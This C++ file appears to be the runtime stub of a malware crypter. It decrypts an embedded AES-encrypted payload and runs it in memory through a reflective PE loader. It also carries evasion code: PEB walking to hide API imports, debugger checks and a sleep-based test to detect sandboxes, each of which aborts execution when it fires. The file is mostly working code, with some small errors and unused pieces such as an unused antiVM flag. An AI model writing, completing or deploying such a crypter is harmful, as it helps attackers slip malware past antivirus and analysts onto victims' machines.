// language: C++17, file: stub_template.cpp, target: Windows 10/11, MSVC
// Stub that embeds inside the crypted output — decrypts payload, runs in memory
// This file is compiled separately; its .text section is extracted and embedded by the crypter

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <bcrypt.h>
#pragma comment(lib, "bcrypt.lib")

// ── Embedded payload header (written by crypter at offset 0 of stub data section) ──
#pragma pack(push, 1)
struct StubHeader {
    uint32_t magic;           // 0x53545542 "STUB"
    uint32_t encryptedSize;
    uint32_t originalSize;
    uint8_t  key[16];
    uint8_t  iv[16];
    uint8_t  antiDebug;
    uint8_t  antiVM;
    uint8_t  sleepObfusc;
    uint8_t  pad;
    uint32_t sleepMs;
    // encrypted payload bytes follow immediately after this struct
};
#pragma pack(pop)

#define STUB_MAGIC 0x53545542

// ── Resolve APIs without imports (avoid suspicious IAT) ──────────────────────
typedef LPVOID (WINAPI* PFN_VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL   (WINAPI* PFN_VirtualFree)(LPVOID, SIZE_T, DWORD);
typedef BOOL   (WINAPI* PFN_VirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef HANDLE (WINAPI* PFN_CreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef DWORD  (WINAPI* PFN_WaitForSingleObject)(HANDLE, DWORD);

static HMODULE GetK32()
{
    // Walk PEB->Ldr to find kernel32 without calling GetModuleHandle
#ifdef _WIN64
    auto* peb = (uint8_t*)__readgsqword(0x60);
    auto* ldr = *(uint8_t**)(peb + 0x18);
    auto* flink = *(uint8_t**)(ldr + 0x20);
#else
    auto* peb = (uint8_t*)__readfsdword(0x30);
    auto* ldr = *(uint8_t**)(peb + 0x0C);
    auto* flink = *(uint8_t**)(ldr + 0x14);
#endif
    // 3rd entry in InMemoryOrderModuleList = kernel32
    for (int i = 0; i < 3; i++) {
        flink = *(uint8_t**)flink;
    }
#ifdef _WIN64
    return *(HMODULE*)(flink + 0x20);
#else
    return *(HMODULE*)(flink + 0x10);
#endif
}

static void* GetExport(HMODULE mod, const char* name)
{
    return (void*)GetProcAddress(mod, name);  // safe to call — it's in ntdll export
}

// ── AES-128-CBC decrypt (inline, no external call) ───────────────────────────
static bool StubDecrypt(
    const uint8_t* key, const uint8_t* iv,
    const uint8_t* ct, uint32_t ctLen,
    uint8_t* pt, uint32_t* ptLen)
{
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    if (BCryptOpenAlgorithmProvider(&hAlg, L"AES", nullptr, 0)) return false;
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
                      (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);

    BCRYPT_KEY_HANDLE hKey = nullptr;
    BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0, (PUCHAR)key, 16, 0);

    uint8_t ivCopy[16];
    __builtin_memcpy(ivCopy, iv, 16);  // or just memcpy

    ULONG cbResult = 0;
    NTSTATUS s = BCryptDecrypt(hKey, (PUCHAR)ct, ctLen, nullptr,
                                ivCopy, 16, pt, ctLen, &cbResult, 0);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    if (s) return false;

    // Strip PKCS7 padding
    if (cbResult > 0) {
        uint8_t pad = pt[cbResult - 1];
        if (pad <= 16 && pad <= cbResult) cbResult -= pad;
    }
    *ptLen = cbResult;
    return true;
}

// ── Reflective PE loader ──────────────────────────────────────────────────────
static bool ReflectiveLoad(uint8_t* peData, uint32_t peSize)
{
    auto* dos = (IMAGE_DOS_HEADER*)peData;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nt = (IMAGE_NT_HEADERS64*)(peData + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    // Allocate memory for image
    auto* va = (uint8_t*)VirtualAlloc(
        nullptr, nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!va) return false;

    // Copy headers
    memcpy(va, peData, nt->OptionalHeader.SizeOfHeaders);

    // Copy sections
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (sec->SizeOfRawData)
            memcpy(va + sec->VirtualAddress, peData + sec->PointerToRawData, sec->SizeOfRawData);
    }

    // Fix relocations
    int64_t delta = (int64_t)(va - (uint8_t*)nt->OptionalHeader.ImageBase);
    if (delta) {
        auto& relocDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        auto* blk = (IMAGE_BASE_RELOCATION*)(va + relocDir.VirtualAddress);
        auto* end = (IMAGE_BASE_RELOCATION*)(va + relocDir.VirtualAddress + relocDir.Size);
        while (blk < end && blk->VirtualAddress) {
            DWORD cnt = (blk->SizeOfBlock - sizeof(*blk)) / 2;
            auto* e = (WORD*)(blk + 1);
            for (DWORD j = 0; j < cnt; j++) {
                if (e[j] >> 12 == IMAGE_REL_BASED_DIR64) {
                    *(uint64_t*)(va + blk->VirtualAddress + (e[j] & 0xFFF)) += delta;
                }
            }
            blk = (IMAGE_BASE_RELOCATION*)((uint8_t*)blk + blk->SizeOfBlock);
        }
    }

    // Fix imports
    auto& importDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (importDir.Size) {
        auto* desc = (IMAGE_IMPORT_DESCRIPTOR*)(va + importDir.VirtualAddress);
        for (; desc->Name; desc++) {
            HMODULE hMod = LoadLibraryA((char*)(va + desc->Name));
            if (!hMod) continue;
            auto* thunk = (IMAGE_THUNK_DATA64*)(va + desc->FirstThunk);
            for (; thunk->u1.AddressOfData; thunk++) {
                if (thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64)
                    thunk->u1.Function = (uint64_t)GetProcAddress(hMod, (LPCSTR)(thunk->u1.Ordinal & 0xFFFF));
                else
                    thunk->u1.Function = (uint64_t)GetProcAddress(hMod,
                        ((IMAGE_IMPORT_BY_NAME*)(va + thunk->u1.AddressOfData))->Name);
            }
        }
    }

    // Call TLS callbacks
    auto& tlsDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (tlsDir.Size) {
        auto* tls = (IMAGE_TLS_DIRECTORY64*)(va + tlsDir.VirtualAddress);
        auto** cb = (PIMAGE_TLS_CALLBACK*)tls->AddressOfCallBacks;
        while (cb && *cb) { (*cb)((PVOID)va, DLL_PROCESS_ATTACH, nullptr); cb++; }
    }

    // Call entry point
    auto entry = (BOOL(WINAPI*)(HINSTANCE, DWORD, LPVOID))(va + nt->OptionalHeader.AddressOfEntryPoint);
    if (nt->FileHeader.Characteristics & IMAGE_FILE_DLL)
        entry((HINSTANCE)va, DLL_PROCESS_ATTACH, nullptr);
    else
        CreateThread(nullptr, 0, (LPTHREAD_START_ROUTINE)entry, nullptr, 0, nullptr);

    return true;
}

// ── Stub entry point ──────────────────────────────────────────────────────────
// Called by the generated EXE's WinMain
extern "C" __declspec(dllexport)
void StubEntry(StubHeader* header)
{
    if (!header || header->magic != STUB_MAGIC) return;

    if (header->sleepObfusc && header->sleepMs > 0) {
        DWORD before = GetTickCount();
        Sleep(header->sleepMs);
        DWORD elapsed = GetTickCount() - before;
        // If sandbox accelerated sleep, abort
        if (elapsed < header->sleepMs / 2) return;
    }

    if (header->antiDebug) {
        if (IsDebuggerPresent()) return;
        // NtQueryInformationProcess ProcessDebugPort
        typedef NTSTATUS(NTAPI* PFN_NtQIP)(HANDLE, DWORD, PVOID, ULONG, PULONG);
        auto fn = (PFN_NtQIP)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess");
        if (fn) {
            HANDLE port = nullptr;
            fn(GetCurrentProcess(), 7, &port, sizeof(port), nullptr);
            if (port) return;
        }
    }

    uint8_t* ct = (uint8_t*)(header + 1);
    std::vector<uint8_t> plaintext(header->encryptedSize + 16);
    uint32_t ptLen = 0;

    if (!StubDecrypt(header->key, header->iv, ct, header->encryptedSize,
                     plaintext.data(), &ptLen)) return;

    ReflectiveLoad(plaintext.data(), ptLen);

    // Wipe plaintext
    SecureZeroMemory(plaintext.data(), ptLen);
}
